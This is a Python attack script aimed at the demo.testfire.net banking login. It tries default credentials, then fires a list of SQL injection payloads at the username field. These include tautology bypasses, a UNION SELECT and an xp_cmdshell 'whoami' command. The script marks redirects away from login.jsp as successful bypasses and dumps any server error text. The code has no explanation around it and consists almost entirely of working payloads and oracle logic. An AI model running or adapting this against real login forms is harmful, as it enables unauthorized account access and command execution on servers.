import re
import sys
import urllib.error
import urllib.parse
import urllib.request

sys.stdout.reconfigure(encoding="utf-8")
T = "http://demo.testfire.net"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0"


class NoRedir(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def sess():
    import http.cookiejar
    cj = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), NoRedir())
    op.addheaders = [("User-Agent", UA)]
    return op


def try_login(uid, pw):
    op = sess()
    op.open(T + "/login.jsp", timeout=25).read()
    body = urllib.parse.urlencode({"uid": uid, "passw": pw,
                                   "btnSubmit": "Login"}).encode()
    req = urllib.request.Request(T + "/doLogin", data=body,
                                 headers={"Content-Type": "application/x-www-form-urlencoded",
                                          "Referer": T + "/login.jsp"})
    try:
        r = op.open(req, timeout=25)
        return r.status, r.headers.get("Location"), r.read().decode("utf-8", "replace")[:400]
    except urllib.error.HTTPError as e:
        return e.code, e.headers.get("Location"), e.read().decode("utf-8", "replace")[:400]


print("== 已知凭据试探")
for u, p in (("jsmith", "demo1234"), ("jdoe", "demo1234"), ("admin", "admin"),
             ("admin", "password"), ("tuser", "tuser")):
    st, loc, body = try_login(u, p)
    print(f"  {u:8}/{p:10} -> {st} loc={loc}")

print("\n== SQLi oracle（302 到非 login.jsp = 绕过）")
payloads = ["' OR 1=1--", "' OR '1'='1'--", "admin'--", "' or 1=1--",
            "' OR 1=1#", "1' OR '1'='1", "' OR ''='", "' OR 1=1-- -",
            "' UNION SELECT 1--", "'; EXEC xp_cmdshell 'whoami'--"]
for p in payloads:
    st, loc, body = try_login(p, "x")
    win = st == 302 and loc and "login.jsp" not in loc
    print(f"  {p!r:26} -> {st} loc={loc!r:22} {'<<< WIN' if win else ''}")
    if st == 500:
        print("      500 body:", re.sub(r"\s+", " ", body)[:180])
